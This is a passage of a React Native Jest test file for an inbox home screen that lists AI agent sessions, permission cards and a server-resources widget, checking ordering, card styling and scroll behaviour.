  const labels = within(screen.getByTestId('work-active'))
    .getAllByRole('button')
    .map((row) => row.props.accessibilityLabel as string)
    .filter((label) => /^(worker|result),/.test(label));
  expect(labels).toEqual(['worker, acme/website, working', 'result, acme/website, working']);
  expect(screen.getAllByText('result')).toHaveLength(1);
});

it('lists recent sessions the sections above do not hold, newest first', async () => {
  const running = session('working', { status: 'running', lastActivityAt: 90 });
  const unread = session('unread', { eventCount: 8, lastSeenEventCount: 2, lastActivityAt: 80 });
  const quiet = Array.from({ length: 12 }, (_, index) =>
    session(`quiet-${String(index)}`, {
      lastMessageAt: index + 1,
      lastActivityAt: 100 - index,
    }),
  );
  await renderInbox([...quiet, running, unread]);
  const recent = within(screen.getByTestId('work-recent'));
  expect(screen.getByText('Recent')).toBeTruthy();
  // Newest first, the two oldest dropped by the limit, and nothing shown twice.
  expect(recent.getAllByText(/^quiet-/).map((row) => row.props.children as string)).toEqual(
    Array.from({ length: 10 }, (_, index) => `quiet-${String(11 - index)}`),
  );
  expect(recent.queryByText('working')).toBeNull();
  expect(recent.queryByText('unread')).toBeNull();
  expect(screen.getAllByText('working')).toHaveLength(1);
});

it('drops retained results when they leave the project, are archived or deleted', async () => {
  const client = fakeClient();
  const unread = session('retained', { eventCount: 5, lastSeenEventCount: 2 });
  const page = (sessions: SessionSummary[], projects = [project]) => (
    <HomeInbox
      onOpenSharedKnowledge={jest.fn()}
      client={client as unknown as VerityClient}
      sessions={sessions}
      projects={projects}
      refreshing={false}
      onRefresh={jest.fn()}
      onOpenSession={jest.fn()}
      onRepairProject={jest.fn()}
    />
  );
  const view = render(page([unread]));
  await act(async () => undefined);
  const read = { ...unread, lastSeenEventCount: 5 };
  view.rerender(page([read]));
  expect(screen.getByText('retained')).toBeTruthy();
  view.rerender(page([{ ...read, projectId: 'other' }]));
  expect(screen.queryByTestId('work-results')).toBeNull();
  expect(within(screen.getByTestId('work-recent')).getByText('retained')).toBeTruthy();
  view.rerender(page([unread]));
  view.rerender(page([read], [{ ...project, archived: true }]));
  expect(screen.queryByText('retained')).toBeNull();
  view.rerender(page([unread]));
  view.rerender(page([read]));
  view.rerender(page([]));
  expect(screen.queryByText('retained')).toBeNull();
});

// Inside "Needs you" a card is one entry of the section's group. Drawing its
// own border and corners as well left a rounded card frame inside the group's
// frame, touching the next row, and selection only outlined the card.
it('draws a decision card as an entry of the work group, filled when selected', async () => {
  // A session with a second decision is still one entry, so the selection
  // fills that one card rather than outlining part of a stacked block.
  const waiting = session('permission', {
    ...question,
    sessionId: 'permission',
    pendingPermissions: ['permission-1'],
    pendingPermissionRequests: [
      {
        toolUseId: 'permission-1',
        tool: 'Write',
        riskClass: 'ask',
        input: { file_path: '/w/a.sh', content: 'ls' },
      },
    ],
    permissionAwaitingInput: true,
  });
  await renderInbox([waiting], fakeClient(), { selectedSessionId: waiting.sessionId });
  // The card's own surface: the first drawn view inside the item.
  const frame = (testID: string) =>
    StyleSheet.flatten(
      screen
        .getByTestId(testID)
        .findAll((node) => typeof node.type === 'string' && node.props.style !== undefined)[0]!
        .props.style,
    ) as Record<string, unknown>;
  const permissionCard = frame('inbox-item-permission');
  expect(permissionCard.borderWidth).toBe(0);
  expect(permissionCard.borderRadius).toBe(0);
  expect(permissionCard.backgroundColor).toBe(lightTheme.colors.surfaceAlt);
  expect(permissionCard.shadowColor).toBeUndefined();
});

// "Needs you" mixed a loose status dot on rows with cards that led with nothing,
// so the entries started at three different insets. Every entry now leads with
// its session's tile, and what it waits for sits on the tile's corner.
it('leads every Needs you entry with the session tile and its corner mark', async () => {
  const permission = session('permission', {
    status: 'awaiting_input',
    permissionAwaitingInput: true,
    pendingPermissions: ['t1'],
    pendingPermissionRequests: [
      {
        toolUseId: 't1',
        tool: 'Write',
        riskClass: 'ask',
        input: { file_path: '/w/a.sh', content: 'ls' },
      },
    ],
  });
  await renderInbox([question, permission]);
  const needs = within(await screen.findByTestId('work-needs-you'));
  // An idle session with an open question: its corner takes the tag's tone.
  expect(needs.getByTestId('work-waiting-form')).toBeOnTheScreen();
  // The permission card leads with the same tile as the rows, the agent's "?" on it.
  const card = within(needs.getByTestId('inbox-item-permission'));
  expect(card.getByTestId('work-agent-permission')).toBeOnTheScreen();
  expect(card.getByLabelText('Waiting for you')).toBeOnTheScreen();
});

// The server widget once landed under the project list instead of here; it
// belongs on Home, below everything else, Shared knowledge included.
it('places the server widget last and scrolls to it after toggling details', async () => {
  const client = fakeClient();
  client.getHostResources.mockResolvedValue({
    observedAt: '2026-11-28T09:08:00.000Z',
    cpu: { percent: 46, cores: 8 },
    memory: { usedBytes: 5, totalBytes: 16 },
    disk: null,
  } as never);
  await renderInbox([question], client);
  expect(await screen.findByTestId('host-figures')).toBeOnTheScreen();
  const order = screen.UNSAFE_root.findAll(
    (node) =>
      typeof node.type === 'string' &&
      (node.props.testID === 'home-shared-knowledge' || node.props.testID === 'host-resources'),
  ).map((node) => node.props.testID as string);
  expect(order).toEqual(['home-shared-knowledge', 'host-resources']);

  const scrollTo = jest.spyOn(ScrollView.prototype, 'scrollTo').mockImplementation(() => {});
  try {
    fireEvent(screen.getByTestId('home-inbox'), 'layout', {
      nativeEvent: { layout: { height: 600 } },
    });
    const card = screen.getByTestId('host-resources');
    const layoutCard = (height: number, y = 550) =>
      fireEvent(card, 'layout', { nativeEvent: { layout: { y, height } } });
    const toggle = screen.getByRole('button', { name: /^Server, CPU/ });
    layoutCard(50);
    expect(scrollTo).not.toHaveBeenCalled();

    fireEvent.press(toggle);
    expect(screen.getByTestId('host-cpu')).toBeOnTheScreen();
    layoutCard(50, 540);
    expect(scrollTo).not.toHaveBeenCalled();
    layoutCard(150);
    expect(scrollTo).toHaveBeenCalledWith({ y: 100 + lightTheme.spacing.xxxl * 2, animated: true });

    layoutCard(150);
    expect(scrollTo).toHaveBeenCalledTimes(1);

    fireEvent.press(toggle);
    expect(screen.queryByTestId('host-cpu')).toBeNull();
    layoutCard(50);
    expect(scrollTo).toHaveBeenCalledTimes(2);
    expect(scrollTo).toHaveBeenLastCalledWith({ y: lightTheme.spacing.lg, animated: true });

    fireEvent.press(toggle);
    fireEvent.press(toggle);
    layoutCard(50);
    expect(scrollTo).toHaveBeenCalledTimes(2);

    const shortFeedBottom = 600 - lightTheme.spacing.lg;
    layoutCard(50, shortFeedBottom - 50);
    fireEvent(screen.getByTestId('home-inbox'), 'scrollBeginDrag');
    fireEvent.scroll(screen.getByTestId('home-inbox'), {
      nativeEvent: { contentOffset: { y: 40 } },
    });
    fireEvent.press(toggle);
    layoutCard(150, shortFeedBottom - 150);
    const clearance = lightTheme.spacing.xxxl * 2 - lightTheme.spacing.lg;
    expect(scrollTo).toHaveBeenLastCalledWith({ y: clearance, animated: true });

    fireEvent.press(toggle);
    layoutCard(50, shortFeedBottom - 50);
    fireEvent.press(toggle);
    layoutCard(150, shortFeedBottom - 50);
    expect(scrollTo).toHaveBeenLastCalledWith({ y: 100 + clearance, animated: true });
    fireEvent.press(toggle);
    layoutCard(50, shortFeedBottom - 50);
    expect(scrollTo).toHaveBeenLastCalledWith({ y: 40, animated: true });
  } finally {
    scrollTo.mockRestore();
  }
});
